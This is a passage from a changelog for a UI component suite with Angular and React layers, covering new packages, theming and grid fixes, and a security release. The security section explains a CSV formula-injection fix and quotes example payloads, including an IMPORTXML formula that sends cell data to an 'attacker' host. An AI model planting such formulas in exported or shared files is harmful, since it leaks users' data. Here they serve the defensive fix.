  same markup from the same engine: all eight views, drag/resize/
  drag-to-create with Escape-cancel, recurrence, resources, reminders, the
  popup, the `<OgeForm>` editor, the built-in context menu, render props,
  an imperative handle and `<OgeSchedulerConfigProvider>`. Both docs pages
  branch; the family is in the parity gate. Fix riding along: the editor's
  default form items are built for the appointment being opened (recurrence
  fields of a recurring appointment are visible on open), not for the
  previously opened one.

- **`@oge-ui/react-tree-list` — the React tree list, at full parity with
  `@oge-ui/tree-list` (roadmap R7).** `<OgeTreeList>` renders flat
  `id`/`parentId` data or nested payloads (`itemsExpr`), loads children lazily
  per expansion from any `DataSource` (with remote filter-match discovery and
  bulk subtree loads for recursive selection), filters client-side with
  ancestor preservation (filter row + operator menu, header filter, search
  panel with highlighting, filter builder, `filterMode`), sorts siblings,
  selects recursively with tri-state checkboxes, pages the visible rows,
  virtualizes rows and columns, edits in all five modes (`addRow(parentKey)` +
  `onInitNewRow`), reparents by drag & drop, speaks WAI-ARIA treegrid on the
  keyboard (and opens context menus from the Menu key / Shift+F10), and ships
  pinned / resizable / reorderable columns, bands, the column chooser,
  `stateKey` persistence and synchronous CSV + outlined Excel export
  (`@oge-ui/react-tree-list/export-excel`). Every Angular input, output and
  public method has its prop, callback or handle member — the
  `docs-tools:parity` gate compares the two tables member for member.
- **One tree engine for both layers.** The Angular tree list's inline data
  model — index, expansion polarity, filter predicate and visible keys, the
  flattened rows, lazy child requests, remote match discovery, subtree loads,
  recursive selection, paging over the flattened rows, the keyboard hierarchy
  hooks, drop validation and in-place reparenting, header-filter values and
  the export shape — moved into `@oge-ui/behavior` as `OgeTreeListCore`, and
  the Angular component was rewired onto it (its 99 specs unchanged). The
  filter-row, header-filter and selection gestures now run on the grid's
  shared helpers, the drop zones on the tree view's `resolveTreeDropPosition`,
  and the outlined workbook builder (`buildTreeExcelWorkbook`) moved to
  `@oge-ui/behavior/export-excel`, re-exported from both tree packages so
  neither public API changed.
- **`@oge-ui/react-grid/foundation`** — the React half of the grid foundation
  (the editing bridge, the reactivity adapter, the filter-builder editor),
  shared with the React tree list exactly as `@oge-ui/grid/foundation` is with
  the Angular one. `@oge-ui/react` re-exports the tree list and bundles its
  stylesheet.
- The tree-list docs pages all branch on the framework switch, section for
  section, with React demos, API tables and `llms.txt` coverage.
- **`@oge-ui/react-bpmn` and `@oge-ui/bpmn-engine` — the BPMN editor in
  React, on one engine (ADR 0003).** The BPMN family's framework-free engine
  now ships as its own commercial package, `@oge-ui/bpmn-engine`: the model,
  the BPMN XML + DI reader/writer, the JSON envelope, SVG export, routing,
  snapping, alignment, rules, the command stack — and the editor core both
  layers run (`OgeBpmnEditorCore`: every tool, pointer gesture, the canvas
  keyboard map, clipboard, search, announcements, autosave and the view
  models), plus the properties-panel view model, the palette key map, the
  message catalog and `@oge-ui/bpmn-engine/testing` sample documents. The
  Angular `@oge-ui/bpmn` is rewired onto it with its public API unchanged
  (97 specs pass with only import paths changed). The new
  `<OgeBpmnEditor>` renders the same `.oge-bpmn-*` markup from the Angular
  SCSS: palette, tool strip, context pad and align flyout, properties
  panel, minimap, element search, header, overlays, pools and lanes —
  controlled `mode` / `zoom` pairs, an `on*` callback per output, a `ref`
  handle per public method and `<OgeBpmnConfigProvider>`. Overlay `html` is
  sanitized into real elements (no `dangerouslySetInnerHTML`). Commercial,
  like the Angular package, and not part of the MIT `@oge-ui/react`
  umbrella.

- **`@oge-ui/react-kanban` and `@oge-ui/kanban-engine`** — the Kanban board
  in React, at full parity with `<oge-kanban>`: columns and swimlanes, WIP
  limits, per-column virtualization, drag & drop with Escape-cancel and edge
  auto-scroll, Ctrl+Arrow keyboard moving with announcements, column reorder
  and add, context menu, toolbar search and the edit dialog, with every input
  as a prop, the models as controlled/uncontrolled pairs, the outputs as `onX`
  callbacks, the methods on a `ref` handle, the templates as `renderCard` /
  `renderColumnHeader` and `<OgeKanbanConfigProvider>` for the config. Both
  layers run the new framework-free, commercially licensed
  `@oge-ui/kanban-engine` (ADR 0003); the Angular `@oge-ui/kanban` was rewired
  onto it with an unchanged public API. Fixed on the way: a move into a cell
  with no midpoint order room dropped the moved card's renumbered order.

- **`@oge-ui/react-charts` — the charts family in React, and
  `@oge-ui/charts-engine` under both layers (ADR 0003).** `<OgeChart>`,
  `<OgePieChart>`, `<OgePolarChart>` and `<OgeRangeSelector>` with every
  member of their Angular counterparts (controlled `visualRange` /
  `selectedPoints` / `selectedSlices` / `value` pairs, `on*` callbacks incl.
  the cancelable `onLegendClick` / `onTooltipShowing`, `ref` handles,
  `renderTooltip` / `renderLegendItem` / `renderAnnotation`,
  `<OgeChartsConfigProvider>`) plus the `@oge-ui/react-charts/export-image`
  entry. They render the Angular markup from the same view models, so the
  Angular stylesheet applies unchanged. The framework-free half of the family
  — scales, series layout, path builders, pie/radar geometry, the new
  cartesian/pie/polar/range-selector view-model builders, keyboard maps, the
  gesture machine, the message catalog and the image exporter — moved out of
  `@oge-ui/charts` into the new commercial `@oge-ui/charts-engine`, and the
  Angular components were rewired onto it with their specs unchanged
  (`@oge-ui/charts`' public API is unchanged). Both packages carry the charts'
  commercial license; neither enters the MIT `@oge-ui/react` umbrella.
  Also fixed on the way, in both layers: an `argumentField` given only through
  `commonSeries` was ignored by argument-axis detection (the docs' stacked
  series demo plotted nothing), and the Angular charts' size observers are now
  disconnected on destroy.

- **`@oge-ui/react-pivot` + `@oge-ui/pivot-engine` (commercial, ADR 0003).**
  The pivot grid's logic above `@oge-ui/core`'s MIT `PivotEngine` — field
  layout, header layout and virtualization math, the remote-store adapter,
  header/measure menus, value filters, the field chooser, keyboard
  navigation, persistence snapshots, the message catalog and the Excel
  workbook builder — moved into the new framework-free `@oge-ui/pivot-engine`,
  and `@oge-ui/pivot` became a thin seam over it (its specs pass unchanged;
  `buildPivotWorkbook` is re-exported from `@oge-ui/pivot/export-excel`, whose
  `exceljs` optional peer now sits on the engine). `@oge-ui/react-pivot`
  renders the same `.oge-pivot-*` markup over the same core: `<OgePivotGrid>`
  with a `fields` array, every input as a prop, `onCellClick` /
  `onCellDblClick` / `onFieldLayoutChange` / `onStateChange`, a `ref` handle
  (`drillDown`, `expandAll`, `state`, `getCsv`, `showFieldChooser`, …),
  `<OgePivotMessagesProvider>`, `stateKey` through `OgeGridStateStorageProvider`,
  and `@oge-ui/react-pivot/export-excel`. The Angular pivot gains the matching
  `[fields]` input (the data twin of `<oge-pivot-field>` children). All three
  pivot-grid docs pages branch to React; the family is in the parity gate.
- **`@oge-ui/react-gantt` and `@oge-ui/gantt-engine` (commercial).** Per ADR
  0003 the Gantt engine left the Angular package for a framework-free,
  commercially licensed `@oge-ui/gantt-engine`: the kernel, the message
  catalog and config defaults, the public types, the pointer-gesture machine
  and `OgeGanttCore` — the whole controller (stores, undo/redo, view models,
  editing pipelines, keyboard map, gestures, context-menu model) — plus the
  `/export-excel`, `/export-pdf` and `/export-image` builders (optional
  `exceljs` / `jspdf` peers). `@oge-ui/gantt` runs on it with an unchanged
  public API (it now also exports `OgeGanttResource`; its `exceljs` /
  `jspdf` optional peers moved to the engine). The new React `<OgeGantt>`
  mirrors every input, output and method (props, `onX` callbacks, a `ref`
  handle, `renderTask` / `renderTooltip`, `<OgeGanttConfigProvider>`) on the
  same core and the same stylesheet, with export entry points taking the
  handle. Not part of the MIT `@oge-ui/react` umbrella.

### Fixed (theming)

- **A `:root` token override now works — on every component.** Each component
  re-declared the full `--oge-*` set on its own host (`.oge-button { --oge-bg:
… }`), and an element's own declaration beats every inherited value, so
  `:root { --oge-accent: … }` silently lost and the documented "scope tokens to
  a subtree" example did nothing. Consumers wrote `html .oge-button, html
.oge-grid, …` bridges listing twenty-odd hosts. The defaults now sit once on
  `:where(:root, .oge-theme-light, [data-oge-theme='light'], …)` — zero
  specificity — so any declaration wins wherever it is placed. Existing
  higher-specificity bridges keep working.
- **Tints follow the accent.** `--oge-accent-soft`, `--oge-accent-25`,
  `--oge-focus-ring`, the focused-row and update-flash tints (previously a
  hard-coded indigo that matched no theme) are now derived from `--oge-accent`:
  set the accent on `:root` and the rest follow.
- **Dark mode is scope-based and ships for everyone.** The theme files listed
  component hosts one by one (the Tailwind bridge covered 12 of them — no
  buttons, inputs or overlays) and lived only in `@oge-ui/grid`, so React-only
  and buttons-only apps had to install the Angular grid to get a dark theme.
  They now target scopes — `.oge-theme-dark` / `[data-oge-theme='dark']`, a new
  `oge-theme-auto` / `data-oge-theme="auto"` that follows
  `prefers-color-scheme`, and `oge-theme-light` for a light island — and ship
  as **`@oge-ui/core/themes/{dark,tailwind,bootstrap}.css`** (the
  `@oge-ui/grid/themes/…` paths keep working). The Bootstrap bridge also
  follows `data-bs-theme` subtrees. `ng add … --theme=<name>` makes
  `@oge-ui/core` a direct dependency so the path resolves under pnpm; before,
  it skipped the theme for any package other than the grid.
- **`sideEffects` no longer lets bundlers drop a theme import.** `@oge-ui/core`
  and `@oge-ui/grid` declared `"sideEffects": false`, so webpack could discard
  `import '@oge-ui/core/themes/dark.css'` from a React entry; both now declare
  `["*.css"]`.
- **Scrollbars are visible.** Every scroll area the suite draws painted its
  thumb in `--oge-border-color`, nearly invisible on a mouse desktop — wide
  grids looked cut off at the right edge with no visible way across. New
  `--oge-scrollbar-thumb` / `-thumb-hover` / `-track` tokens (dark values
  included) drive them all.
- **Misspelt tokens that always rendered their fallback:** the form hint and
  empty text read `--oge-text-muted` (grey `#6b7280` on every theme, dark
  included), the gantt scale border `--oge-border`, the splitter's empty text
  `--oge-muted-text-color`. All now read real tokens, and a spec fails the
  build when a stylesheet reads an undeclared token.
- **White text on the accent in dark mode.** The pager's current page and the
  gantt/kanban primary buttons hard-coded `#fff`, which fails contrast on the
  dark theme's light-blue accent; they use `--oge-severity-contrast`.
- New tokens: `--oge-row-alt-bg`, `--oge-row-focused-bg`,
  `--oge-update-flash-bg`, `--oge-skeleton-color`, `--oge-switch-thumb`,
  `--oge-font-mono`, `--oge-scrollbar-*` — each previously a literal fallback
  inside one component.

### Added (grid)

- **Keyboard context menus.** The Menu key and Shift+F10 on a focused body or
  header cell open the row / header menu at the cell (start/bottom corner,
  RTL-aware); the native `contextmenu` echo some browsers send afterwards is
  swallowed, a real right-click never is. `OgeContextMenuEvent` and
  `OgeHeaderContextMenuEvent` gain `source: 'pointer' | 'keyboard'` and the
  originating `event`. Grid, tree list and React grid share one helper in
  `@oge-ui/behavior`.
- **Immediate change events:** `sortChanged` `{ sort, previousSort }` and
  `pageChanged` fire in the same frame as the change — `stateChange` is
  debounced, so a caption or a server request following it lagged the click.
- **Evented expand/collapse** for group and master-detail rows:
  `rowExpanding` / `rowCollapsing` (cancelable) and `rowExpanded` /
  `rowCollapsed`, from pointer, keyboard and `expandRow()` / `collapseRow()`
  alike. `focusedCellChanged` reports keyboard/pointer cell moves. Both close
  ROADMAP rows that sat at "Partial".
- **`alignment` on columns** (`'start' | 'center' | 'end'`, logical). The
  `dataType="number"` default stays end-aligned; headers now follow their
  cells, so a number column's caption sits over its figures.
- **Programmatic columns carry every column option.** `[columns]` accepted
  only `{ field, caption }`; `OgeColumnDef<T>` now mirrors `<oge-column>`
  (types, widths, lookups, summaries, templates as `TemplateRef`s…). It is
  the way to build a wrapper component around the grid — Angular's content
  queries never see `<oge-column>`s projected through another component.
  Tree list too.
- **`showColumnChooser(anchor?)` / `hideColumnChooser()`** — open the chooser
  from your own header bar with `columnChooser` off, so the grid draws no
  second toolbar row. **`getTotalSummaryValue(field, type?)`**.
- **Toolbar placement:** `ogeToolbar="before" | "center" | "after"` (bare =
  after, as before) — filters and primary actions on the start edge.
- **Grouping from the header menu without the group panel:**
  `grouping: { contextMenuEnabled: true }`.
- **Date-range filter** in the filter row: date columns offer a `between`
  operator that swaps the cell to a date-range picker (whole days, either end
  open).
- **`exportCsv(fileName, options)`** takes `getCsv()`'s options
  (`customizeCell`, `scope`…), so a customized export still fires `exporting`.
- **`CursorDataSource`** (`@oge-ui/core`) adapts a cursor-paginated endpoint
  (`?after=…` → `{ items, nextCursor }`) to the grid: pair it with infinite
  scrolling; each page is fetched once per query and concurrent windows share
  one walk.

### Fixed (grid)

- **Dates grouped by object identity**: two rows holding `new Date(…)` for the
  same moment became two groups. Dates now bucket by value, and date columns
  group by calendar day by default (`groupInterval: 'day' | 'month' |
'year'`, sent to servers as `LoadOptions.group[].interval`; deferred groups
  fetch their children with a matching date range).
- **A stored `stateKey` grouping overrode a bound `[groupBy]`.** A bound
  `groupBy` is controlled and now wins.
- **"Box in a box" in the filter row**: `.oge-filter-input` gave the editor
  components' hosts a second border and padding.
- **Row right-click did nothing in the React grid** unless `renderRow` was
  set — standard rows had no `onContextMenu` binding.

### Changed (bundle size)

- **The grid no longer ships `@oge-ui/forms` in your initial bundle.** Form
  and popup editing render their `<oge-form>` inside `@defer`, so forms and
  its tabs/upload/navigation cone load when a form editor first opens. Measured
  on a minimal CLI app rendering one `<oge-grid>`: initial JS 1,080 KB →
  913 KB, with a 184 KB lazy chunk.

- **Per-component entry points for `@oge-ui/inputs` and `@oge-ui/layout`**
  (`@oge-ui/inputs/text-box`, `@oge-ui/inputs/date-box`, `@oge-ui/layout/toolbar`,
  …). `@oge-ui/inputs` and `@oge-ui/layout` still export everything, unchanged.
  Each family used to be one module, and bundlers split code per module: when
  two lazily loaded parts of an app used different editors, all of inputs landed
  in the eager chunk. The suite's own packages now import per component; apps
  can too. Same one-grid measurement: **913 KB → 704 KB** initial (1,080 KB
  before this release).

### Added (all Angular families)

- **Switch the UI language at runtime.** Every `provideOge…Config()` (all 25)
  also accepts a function: `provideOgeGridConfig(() => ({ messages: lang() ===
'tr' ? TR : {} }))`. The config then follows the signals the function reads,
  and components re-render their strings — and, with `locale`, their Intl
  formats — without a reload; apps no longer have to fetch the catalog before
  `bootstrapApplication`. The object form is unchanged. (React providers
  already re-resolve when their `config` prop changes.)

### Fixed (inputs)

- **The number box ignored `provideOgeInputsConfig({ locale })`** and parsed
  with `LOCALE_ID` (en-US unless set), so "1.250,50" became 1.2505 in an app
  that set its locale through the config — the date editors already honoured
  it.
- New **`[width]`** on every text-style field (number = px, or any CSS length)
  — `--oge-input-width` was global only.
- Under Signal Forms `[formField]`, the schema's `maxLength()` already drives
  the counter and the native `maxlength` — do not bind `[maxLength]` as well
  (Angular rejects it, NG8022). Now covered by a test and documented.

## 0.13.1 — 2026-09-06

Every package moves to 0.13.1 together. A patch release by version number, but
the substance is a security pass over the whole suite plus the React grid's
remaining slices — see below.

### Fixed (security)

- **No component uses a trusted-HTML API any more.** Search highlighting was
  the last one: the kernel escaped the cell text and the grid, tree list and
  tree view handed the result to `bypassSecurityTrustHtml` (Angular) or
  `dangerouslySetInnerHTML` (React). Safe, but unusable — a codebase that bans
  those APIs by lint rule lost those components outright, and a grid showing
  reported, hostile content is exactly where such a ban lives. The new
  `buildSearchHighlightSegments` returns the matched and unmatched _runs_ of
  the text and each layer emits real text nodes and `<mark>` elements, so the
  sink is gone rather than defended. `buildSearchHighlightHtml` stays exported
  and deprecated for hosts that were calling it directly.

- **`?framework=react` was silently dropped on every redirecting docs page.**
  Angular's string `redirectTo` builds a `UrlTree` with no query params, and
  under SSR that became an HTTP 302 that stripped them before the bundle
  loaded — so a React reader following a shared link to `…/tabs/routed` landed
  on the Angular version of a page their layer does not cover, with none of
  the coverage notice that exists to prevent exactly that. The three child
  redirects now use the function form and carry the query string across.

- **CSV formula injection (CWE-1236) in every exporter.** `getCsv()` /
  `exportCsv()` on the grid, tree list and pivot — and the clipboard TSV path
  — quoted cells per RFC 4180 but left a cell opening with `=`, `+`, `-`, `@`,
  tab or CR intact, so a spreadsheet evaluated it on open (`=cmd|…!A1`,
  `=IMPORTXML("http://attacker/?"&A1)`). Those cells now carry a leading
  apostrophe. Plain numbers are exempt, so a `-5` column stays numeric, and
  `formulaGuard: false` opts out for machine-read output. The `.xlsx`
  exporters write typed cells and were never affected.
- **`javascript:` URLs executed from React `href`/`src` bindings.** Angular's
  `[href]` sanitizes through `DomSanitizer`; React's does not, so a
  data-driven `url` on a menu item, breadcrumb or menubar item ran on click in
  the React layer only. `<OgeMenuList>`, `<OgeBreadcrumb>`, `<OgeMenubar>`,
  the three select-family item images, the file uploader preview and the
  uploader's own download anchor now route through the new `sanitizeUrl` /
  `sanitizeResourceUrl` (exported from `@oge-ui/behavior`, for host code that
  renders links from the same data).
- **`<OgeCalendar>` (React) opened on the current month** instead of the month
  of its bound value: the re-anchor effect only ran on a _later_ value change,
  while Angular's `onValueWritten` runs for the initial write too. Only
  visible outside the month a fixture was written in — which is why the spec
  suite caught it in September and not in August.

### Added

- **`@oge-ui/react-grid` slices C and D.** Editing in all five modes —
  `cell`, `row`, `batch`, `popup` and `form` (the last two through a real
  `<OgeForm>`) — with the command column, the add/save/discard toolbar,
  `addRow` / `editRow` / `deleteRow` / `saveChanges` / `discardChanges` /
  `hasChanges` on the handle, the ten editing events, and per-column
  `editable` / `required` / `validators` / `renderEditor`. Plus the Excel-style
  header filter (dates grouped by year), the filter panel with the visual
  filter builder (`<OgeFilterBuilderGroup>`), a controlled `filterValue`, the
  column chooser (drag to reorder), column bands via `bandCaption`, row and
  header context menus, `highlightChanges`, and deferred selection
  (`selectionDeferred` / `selectionFilter`).

  None of it is a reimplementation: `OgeGridEditingCore`'s editor bridge was
  designed for this split — Angular fills it with `FormControl`s, React with
  draft state — and the header-filter, filter-builder and selection kernels
  are the same `@oge-ui/behavior` functions the Angular grid calls.

- **`@oge-ui/react-grid/export-excel` and `/export-pdf`.**
  `exportGridToExcel(handle, options)` and `exportGridToPdf(handle, options)`,
  taking the grid's imperative handle where the Angular signature takes the
  component. Getting there meant doing what the workspace's sharing rule asks
  instead of the easy thing: the pure `buildExcelWorkbook` and
  `buildPdfDocument` moved into the new `@oge-ui/behavior/export-excel` and
  `@oge-ui/behavior/export-pdf` entry points — non-trivial and framework-free,
  so extracted rather than copied — with `exceljs`, `jspdf` and
  `jspdf-autotable` as optional peers there. `@oge-ui/grid/export-*` keeps its
  download flow and re-exports the builder, so its public API is unchanged.

  What is still outstanding before the React grid joins the parity gate is
  documentation, not code: six feature pages still show the React shell notice
  rather than branching.

### Changed

- Angular `22.0.6 → 22.1.5` (with the CLI/devkit at `22.1.7`), Nx
  `23.1.0 → 23.2.0`, Vite `8.0.9 → 8.2.2`, esbuild `0.27 → 0.28`, plus `qs`
  and `uuid` overrides — `npm audit` goes from 40 findings (27 high) to zero.
  The high one that mattered was `@angular/platform-server`'s SSR XSS
  (GHSA-vpx6-8pjr-4g3v), which the docs site prerenders through. The unused
  `@angular-devkit/build-angular` direct dependency was dropped; the workspace
  builds on `@angular/build` only.
- CI gains an `audit` job (fails at moderate and above), a CodeQL
  `security-extended` scan, and Dependabot with the Angular and Nx families
  grouped so peer resolution never sees a partial bump.
- The docs site sends a full security-header set (CSP, HSTS, frame-ancestors,
  Permissions-Policy, COOP/CORP) and publishes `/.well-known/security.txt`.
- `SECURITY.md` now states what the suite actually does with untrusted data —
  including that upload validation is UX, not a server control — and
  `docs/ARCHITECTURE.md` records the same rules as workspace invariants.

## 0.13.0 — 2026-08-23

### React layer: three more families

- **`@oge-ui/react-overlay`** is now the whole overlay family: `<OgeTooltip>`,
  `<OgeContextMenu>`, `<OgeModal>` + `OgeModalProvider` (async close guards,
  drag/resize, focus trap, initial-focus resolution) and `<OgeToastRegion>` +
  `useOgeToast` (stacking, pause-on-hover timers, coalescing, promise morphing)
  join the anchored panel and the menu. The tooltip, modal and toast cores
  moved into `@oge-ui/behavior` and the Angular overlay was rewired onto them.
- **`@oge-ui/react-upload`** — `<OgeFileUploader>` with its 28 callbacks and
  six render-prop slots, `<OgeUploadDropZone>` / `<OgeUploadTrigger>`, config
  and transport providers. The upload engine (chunk planning, queue, XHR
  adapter, drag/paste reading, validation) and a new `OgeFileUploaderCore`
  list machine moved into `@oge-ui/behavior`; the Angular uploader is now a
  thin seam over them (83 specs unchanged). `<OgeForm>`'s `fileUploader`
  editor renders the real uploader — the last forms exception closed.
- **`@oge-ui/react-grid`** (new) — `<OgeGrid>` and `<OgePager>` over the grid
  engine, shipped **in slices** because the Angular grid is the suite's
  largest surface. Slices A and B are in: multi-column sorting, a typed filter
  row with an operator menu, global search, paging, row and column
  virtualization with measured heights, windowed remote loading and infinite
  scrolling, single/multiple/checkbox selection with shift ranges and Ctrl+A,
  Excel-like keyboard navigation, a focused row, pinned/resizable/reorderable
  columns, responsive hiding, `stateKey` persistence, CSV and clipboard —
  plus grouping with a drag-and-drop group panel, group/footer/total
  summaries, custom summaries and deferred group loading, master-detail
  (`renderDetail`), `renderRow` / `renderNoData`, and row drag with
  `onRowReordered`. Editing, header filters, the filter builder, column
  chooser and context menus are the next slices; every gap is dated and
  recorded in `docs/REACT-PARITY.md`, and the React API table documents
  exactly what ships.
- **`@oge-ui/react`** re-exports the three and its combined stylesheet
  includes them.

### `@oge-ui/behavior`

- Grid engine additions: `OgeGridStateCore` (the state slices composed, with
  `loadOptions`, the serializable snapshot and the cross-slice invariants as
  a host-driven `reconcile()`), `OgeGridDataCore` (switchMap loads, windowed
  block fetching, push patching — the framework-free port of the Angular data
  adapter), and the grid's message catalog, config shape, option objects and
  event payloads, single-sourced for both layers. `@oge-ui/grid` re-exports
  them unchanged.
- The pager's stylesheet moved to `packages/grid/src/lib/pager/pager.scss`,
  loaded by the Angular pager and compiled into the React grid's
  `styles.css` — one pager stylesheet, two render layers.

### Docs site

- **Prerendered.** All 108 routes are now static HTML (Angular SSG) with a
  per-route `<title>` (`<Component> | OGE UI`), canonical URL and meta
  description — the cause of the "discovered, not indexed" backlog in Search
  Console. `robots.txt` explicitly allows the AI crawlers (GPTBot, ClaudeBot,
  PerplexityBot, Google-Extended, CCBot, …) and names the sitemap; the Vercel
  rewrite falls back to `index.csr.html` for unknown routes.
- The React views of the overlay, upload and data-grid families render on the
  same routes as the Angular views (ADR 0002); the `llms.txt` generator no
  longer drops `<code>&lt;Tag&gt;</code>` spans.

## 0.12.0 — 2026-08-14

### New render layer: React

The suite now ships a **native React layer** — real React components, not
wrappers. One framework-free engine drives both layers (ADR 0001): data
arithmetic in `@oge-ui/core`, interaction and accessibility in
`@oge-ui/behavior`, one stylesheet, one message table. Every family extracted
to the engine was rewired in Angular in the same change, with its existing
specs passing unchanged.

- **`@oge-ui/react`** — umbrella package; installs and re-exports every
  `@oge-ui/react-*` family so an app can install once and import from one path.
- **`@oge-ui/react-overlay`** — the anchored-panel substrate: viewport-aware
  positioning with flip and clamp, the single Escape stack, focus trap,
  ref-counted scroll lock.
- **`@oge-ui/react-buttons`**, **`@oge-ui/react-inputs`**,
  **`@oge-ui/react-tabs`**, **`@oge-ui/react-layout`**,
  **`@oge-ui/react-navigation`** — the five component families, API member for
  API member with their Angular counterparts. React idioms where the framework
  requires them: controlled/uncontrolled pairs (`value` + `onValueChange` /
  `defaultValue`), imperative handles through `forwardRef`, render props in
  place of `TemplateRef`, context providers in place of DI tokens. Every
  deliberate difference is recorded in `docs/REACT-PARITY.md`.

The docs are **one site, not two**: a global framework switch stamps
`<html data-framework>`, rides in the URL as `?framework=react`, and every
component page renders the chosen layer on the same route. Coverage is
page-granular, so a React reader on an Angular-only page gets a notice instead
of syntax they cannot use. A cross-framework parity gate compares the two API
tables member for member on every build.

### New package

- **`@oge-ui/upload`** — file uploader with a transport engine (chunking,
  retry, progress, abort), drag & drop from an external drop zone, per-file
  validation with the rejection reason kept on the list, and a roving-tabindex
  file list.

### `@oge-ui/behavior`

- The shared engine grew to cover the input commit/debounce pipeline, the
  select-list machine (filtering, grouping, lazy item sources), the dropdown
  virtualizer, number/date/calendar/slider math, the anchored-panel machine and
  the layout, tabs and navigation decision layers.
- **Now tested framework-free**: every module carrying a decision has a spec
  beside it (49 → 664 tests), plus a barrel guard, since that barrel is the
  React layer's entire import surface. Two defects it found: the scroll lock
  could leave its own `padding-right` behind on release, and the React tree
  view painted its first frame with no roving tab stop, which made the
  virtualized tree a scrollable region with no keyboard access (WCAG 2.1.1).

### Accessibility

- In-prose links across the docs site now carry a persistent underline
  (axe `link-in-text-block`) — colour alone was the only signal.

## 0.11.0 — 2026-08-11

### New package

- **`@oge-ui/charts`** (commercial) — data visualization on a
  **dependency-free SVG kernel** (no D3, no Chart.js, no canvas library; the
  only suite dependency is `core`). `<oge-chart>` ships sixteen cartesian
  series types — `line`, `spline`, `stepLine`, `area`, `splineArea`,
  `stepArea`, `stackedArea`, `fullStackedArea`, `bar`, `stackedBar`,
  `fullStackedBar`, `rangeBar`, `scatter`, `bubble`, `rangeArea`,
  `candlestick` — over pure engines for 1-2-5 nice-tick scales,
  calendar-true time axes, logarithmic axes, multi value axes, stacking with
  separate negative branches and strip lines. Interaction: cursor-centered
  wheel zoom, drag-select zoom and Shift-pan with Escape reset
  (`[(visualRange)]` two-way), crosshair, single/`shared` tooltips with
  templates, an interactive legend that spotlights its series on hover,
  point/series selection, plot annotations (`point` callouts and `text`
  labels with an HTML template) and per-series value labels.
  `<oge-pie-chart>` adds pie/doughnut with anti-overlap outside labels and
  small-value grouping; `<oge-polar-chart>` adds radar/polar (line/area
  loops, scatter, sector bars, `spider` grids); `<oge-range-selector>` is
  the overview strip whose `[(value)]` pairs with a chart's
  `[(visualRange)]`. **Performance:** one `<path>` per series plus automatic
  **LTTB downsampling** to ~one point per pixel for oversized series (50k+
  points fluid; hit-testing keeps the full data). **Accessibility** (no APG
  chart pattern exists): `role="img"` labels, a screen-reader data table,
  real legend buttons and keyboard point inspection with live-region
  announcements — none of the reference libraries ship the latter two.
  Image export lives in the dependency-free `@oge-ui/charts/export-image`
  entry (inline-styled SVG serialization + PNG rasterization).

### `@oge-ui/gantt`

- **v0.2 feature wave:** `workCalendar` work-time calendars (off-day
  shading; auto-scheduling rolls pushed starts onto working days and keeps
  durations in working days) with per-resource `calendar` overrides;
  multi-resource assignment (scalar or array `resourceId` stores with
  shape-preserving write-back, a tag editor in the dialog and bar labels);
  `showResourceWorkload` utilization band with overallocation marks; hover
  tooltips with `*ogeGanttTooltipTemplate`; and three lazy export entry
  points — `export-excel` (exceljs), `export-pdf` (jspdf, the chart drawn
  as vector graphics) and the dependency-free `export-image` PNG.
- **Usability wave:** built-in right-click menu (edit, new task/subtask,
  indent/outdent, delete), double-click or **draw on empty chart space** to
  create a task at that date, MS Project-style Alt+Shift+Left/Right
  reparenting, a toolbar Today button, an empty state with a create
  shortcut — plus a visual refresh (segmented toolbar pills, gradient bars
  with hover lift, glowing today line).
- **Fixes from live use:** resize handles are reachable again (bar labels
  no longer intercept the pointer), dragging the earliest/latest task no
  longer re-anchors the whole chart (the rendered range only widens), and
  tooltips/drag tips never disappear under the sticky scale header.

### `@oge-ui/scheduler`

- Built-in right-click menu: edit/delete on chips through the guarded
  pipelines (recurrence occurrence/series scope included) and a prefilled
  "new appointment" on empty cells; toolbar and chips share the new visual
  language (segmented pills, gradient chips, glowing now-line).

### i18n

- Config-level `locale` for the scheduler and the date editors
  (`OgeInputsConfig.locale` / `OgeSchedulerConfig.locale`; per-instance
  `[locale]` wins) — the same pattern the gantt and charts shipped with.

## 0.10.0 — 2026-08-10

### New components

- **`OgeMenubar`** (`@oge-ui/navigation`) — the WAI-ARIA APG menubar: roving
  tabindex, the full keyboard walk (a leaf's ArrowRight hops to the next bar
  item with its menu open, Escape unwinds one level at a time), `openMode`
  `click | hover` on the top level only, and a **container-width** hamburger
  collapse (`compactBelow`, core's pure `resolveMenubarCompact`). `url` items
  are real links, `activeKey` renders `aria-current="page"` — no router
  dependency. The docs open with the APG's own caveat that a `<nav>` of links
  usually serves site navigation better.
- **`OgeBreadcrumb`** (`@oge-ui/navigation`) — the APG breadcrumb verbatim:
  a `<nav>` landmark, an ordered list of real links, `aria-current="page"` on
  the non-interactive last crumb, and **no invented keyboard behavior**.
  `collapseMode: 'auto'` folds the oldest middle crumbs against the
  container width (core's `fitToolbarItems` reused, no second kernel) — and
  unlike the references the collapsed crumbs stay reachable as links in the
  ellipsis menu.
- **`OgeSlider` + `OgeRangeSlider`** (`@oge-ui/inputs`) — the APG slider and
  multi-thumb patterns as bare editors on `OgeControlBase` (Signal Forms,
  reactive and `[(value)]` with zero new bridge code): live drag commits
  throttled by `[debounce]`, `slideEnded` at release, **Escape cancels the
  gesture** (no reference slider offers it), dynamic aria constraints between
  range thumbs (`minRange`), `formatValue` feeding the bubble, the end labels
  and `aria-valuetext` alike, ticks with labels, Kendo-style `showButtons`,
  and `editorType: 'slider'` inside `<oge-form>`.
- **`OgeProgressBar` + `OgeLoadIndicator` + `OgeSkeleton`**
  (`@oge-ui/layout`) — the loading trio canonicalizing the hand-drawn
  spinners and shimmers across the suite. `role="progressbar"` with the ARIA
  rule most libraries miss: **indeterminate omits `aria-valuenow`** entirely
  (`value: null`); `bufferValue` and `chunkCount` variants, `severity`
  colors, a one-shot `completed`; the ring slows rather than freezes under
  `prefers-reduced-motion`; the skeleton is always `aria-hidden` decoration
  with a `lines` input rendering the tapered multi-line placeholder stack.

### Changed

- The canonical `OgeMenuItem` (`@oge-ui/overlay`) grew **nested submenus**
  (`items` on any item — one anchored panel per level on the shared Escape
  stack; `'escape'`/`'back'` absorbed per level, `'select'`/`'tab'` chained
  to the root owner), plus `url` link rows, `badge` and
  `shortcut`/`aria-keyshortcuts`. Every menu owner — grid and tree-list
  context menus, the drop-down button, the toolbar overflow — inherits all of
  it with zero consumer changes.
- The grid's filler-row class is now `.oge-grid-skeleton` (the canonical
  component owns `.oge-skeleton`), and the shared `.oge-spinner` gained its
  missing `prefers-reduced-motion` rule.
- The accordion docs page's first demo is `collapsible`, so the page's first
  touch toggles intuitively; the non-collapsible contract lives in the
  switches demo.

### Fixed

